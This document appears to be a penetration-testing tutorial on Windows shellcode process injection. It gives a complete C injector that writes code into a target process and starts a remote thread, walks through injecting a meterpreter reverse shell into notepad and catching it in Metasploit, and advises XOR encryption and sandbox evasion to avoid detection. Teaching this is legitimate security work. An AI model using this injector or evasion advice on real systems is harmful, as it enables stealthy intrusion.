# **Process Injection**

Process injection is an advanced penetration testing technique used by experienced penetration testers to introduce malicious code into non-malicious processes, infiltrating stealthily without detection and response solutions. Also referred to as shellcode injection, process injection employs various mechanisms and methodologies in its quest. We will explore its theory as well as different forms of shellcode injection used to meet its objectives here in our comprehensive guide on process injection! Prepare to explore this extraordinary world of process injection! 

## **An Introduction to Process Injection**

Process injection is a technique that uses code injection into non-malicious processes to enable stealthy system infection. By injecting code into legitimate processes, attackers can avoid detection while accessing memory, resources, and even elevated privileges belonging to that process. Its main goal is privilege escalation, which allows attackers to compromise other users on the system.

## **Understand Processes**

Prior to delving deeper into process injection, we must understand its core concepts: processes. Simply put, a process is an executing program consisting of a private virtual address space and executable program as well as handles for open handles that need opening, security context contexts, context IDs, process IDs, process IDs, and process IDs threads; each process has its own memory space thread and security context ID.

### **Virtual Address Space**

> * A process's virtual address space refers to the memory that it can access. 

> * This space may either be private or shared, with private memory accessed only by itself while shared memory is mapped on disk and shared between multiple processes. 

> * Tools like VMMap can help visualize these virtual address spaces for better insight.

## **Table of Handles**

Handles, which represent system resources such as files, threads, processes, and more, can be seen in a table of handles that contains references for all open handles associated with one process. Tools like Process Explorer can give insight into all open handles associated with one process.

## **Tokens**

Every process needs an access token that establishes its security context. An access token consists of several components, such as security identifiers (SIDs) for accounts and groups held by users or groups, privileges held by those groups, etc. Process Explorer can help you understand a process's access token by showing its constituent parts.

### **Threads**

A thread is the component of a process responsible for running code. It maintains the state of CPU registers, security context, and overall process state - plus any additional tasks that might run concurrently on it. A process may contain multiple threads executing independently within it.

## **Exploring Privileges and Integrity**

> * Privileges play an essential part in process injection.
 
> * They determine which system-level operations a process can carry out and include SeDebugPrivilege, SeImpersonatePrivilege, and SeTcbPrivilege as examples of commonly-held privileges. 

> * Access tokens provide more detail regarding the security context of processes, including their owner, group memberships, and impersonation levels - understanding both types are vital to successfully injecting processes.

### **Shellcode Injection **

Shellcode injection (also known as Portable Executable (PE) injection) is a popular means of process injection that involves writing malicious code into another process's virtual address space and executing it within it. Steps involved with shellcode injection include:

> * Opening a handle to the victim process.

> * Allocating memory within the target process.

> * Writing shellcode into allocated memory space

> * initiating its execution via new threads.

## **Generating Shellcode as the Key to Success**

Shellcode is at the core of process injection techniques, containing malicious code that will be introduced into target processes. When creating shellcode, it is vitally important to take extra caution in its generation - using it from online sources can often be detected by security solutions; to bypass such detections and for greater protection, it should instead be encrypted using XOR operations - tools like msfvenom can be used to generate it for this purpose before being encrypted using this technique.

### **Exhibit: Working Example of Shellcode Injection**

To demonstrate the power of shellcode injection, let's run through an example that illustrates it. 

Let us examine the following code

`#include <windows.h>`
`#include <stdio.h>`

`const char* k = "[+]";`
`const char* i = "[*]";`
`const char* e = "[-]";`
`DWORD PID, TID = NULL;`
`LPVOID rBuffer = NULL;`
`HANDLE hProcess, hThread = NULL;`

`unsigned char shellcode[] = /*SHELLCODE GOES HERE*/;`

`int main (int argc, char* argv[]){`
`if(argc < 2){`

    `printf("%s Usage: program.exe <PID>\n", e);`
    `return EXIT_FAILURE;`
`}`

`PID = atoi(argv[1]);`
`printf("%s Trying to open a handle to process (%ld)\n", i, PID);`

`/*1. Open a handle to the process*/`

`hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, PID);`
`printf("%s Got a handle to the process!\n\\---0x%p\n", k, hProcess);`

`if(hProcess==NULL){`
    `printf("%s Could'nt get a handle to the process (%ld), error: %ld\n", e, PID, GetLastError());`
    `return EXIT_FAILURE;`
`}`
`/*2. Allocate space to the process memory*/`

`rBuffer = VirtualAllocEx(hProcess, NULL, sizeof(shellcode), (MEM_COMMIT | MEM_RESERVE), PAGE_EXECUTE_READWRITE);`
`printf("%s Allocated %zu bytes of memory of process (%ld) with rwx permissions\n",k, sizeof(shellcode), PID);`

`/*3. Write the shellcode to the memory*/`

`WriteProcessMemory(hProcess, rBuffer, shellcode, sizeof(shellcode), NULL);`
`printf("%s Wrote %zu bytes to process (%ld) memory\n",k, sizeof(shellcode), PID);`

`/*4. Create Thread to run our payload*/`

`hThread = CreateRemoteThreadEx(hProcess, NULL, 0,(LPTHREAD_START_ROUTINE)rBuffer, NULL, 0, 0, &TID);`

`if(hThread==NULL){`
    `printf("%s Could'nt get a handle to the thread, error: %ld\n", e, GetLastError());`
    `CloseHandle(hProcess);`
    `return EXIT_FAILURE;`


`printf("%s Got a handle to the thread(%ld)\n\\---0x%p\n", k, TID, hThread);`

`printf("%s Waiting for thread to finish executing\n", k);`
`WaitForSingleObject(hThread, INFINITE );`
`printf("%s Thread finished executing\n", k);`

`printf("%s Cleaning up\n", i);`
`CloseHandle(hThread);`
`CloseHandle(hProcess);`

`return EXIT_SUCCESS;`

`}`

> * The program takes a process ID (PID) as a command-line argument. 

> * It attempts to open a handle to the specified process using OpenProcess() with full access rights (PROCESS_ALL_ACCESS).

> * If successful, it allocates memory within the target process using VirtualAllocEx() to store the shellcode. The memory allocation is set with read, write, and execute permissions (PAGE_EXECUTE_READWRITE).

> * The program then writes the shellcode into the allocated memory space within the target process using WriteProcessMemory().

> * After writing the shellcode, it creates a remote thread within the target process to execute the injected code using CreateRemoteThreadEx(). This effectively starts a new thread within the target process, with the thread's entry point set to the beginning of the injected shellcode.

> * Finally, the program waits for the remote thread to finish executing by calling WaitForSingleObject() with an infinite timeout, ensuring that the injected code completes its execution before proceeding.

> * Once the remote thread has finished executing, the program closes the handles to the remote thread and the target process using CloseHandle().

Let us see this in action

> * We will first generate a meterpreter reverse shell shellcode 

![image](https://github.com/Redfox-Secuirty/Process-Injection-Harnessing-the-Power-of-Shellcode/assets/173128884/26c4ebd3-832f-4f9b-9e39-c70e0806ec8d)

> * Next, we will paste the generated shellcode into the code above and compile it.

> * Once compiled, let us spawn a legitimate process, here notepad and get its PID.

> * Now, we will execute the compiled code with the PID of notepad.

![image](https://github.com/Redfox-Secuirty/Process-Injection-Harnessing-the-Power-of-Shellcode/assets/173128884/361c8d70-9bba-4aaa-9226-e3ed6a260f38)

> * Simultaneously, let us configure a listener in Metasploit with the exploit/multi/handler module.

![image](https://github.com/Redfox-Secuirty/Process-Injection-Harnessing-the-Power-of-Shellcode/assets/173128884/d77b47dc-0d9d-41a3-b4f4-0645ec88f800)

> * We can see that we get a reverse shell with the shellcode we had injected which got executed through process injection

![image](https://github.com/Redfox-Secuirty/Process-Injection-Harnessing-the-Power-of-Shellcode/assets/173128884/dd6f6b6f-5dfc-46a6-b952-ccb9223f91b9)

### **Next Steps: Advance Your Injection Techniques**

Though our showcase example provides a solid basis for shellcode injection, there are various ways you can further advance your techniques. Potential enhancements could include automating victim PID detection and reducing permission requests in OpenProcess, using safer memory allocation strategies, calling functions from WinAPIs directly, and employing sandbox evasion techniques - continually refining your injection techniques will keep detection mechanisms at bay.

### **TL;DR**

Process injection (or shellcode injection) is an extremely powerful technique used by penetration testers to bypass defenses and gain unauthorized access to systems. By understanding its theory and exploring various injection methods and continuously improving your technique, process injection can become an indispensable weapon against cybersecurity attacks. Remember: with great power comes great responsibility: use your skills ethically and responsibly in order to protect systems while strengthening cybersecurity defences.

Once you have an in-depth knowledge of process injection and shellcode injection, take full advantage of it and explore all its possibilities!









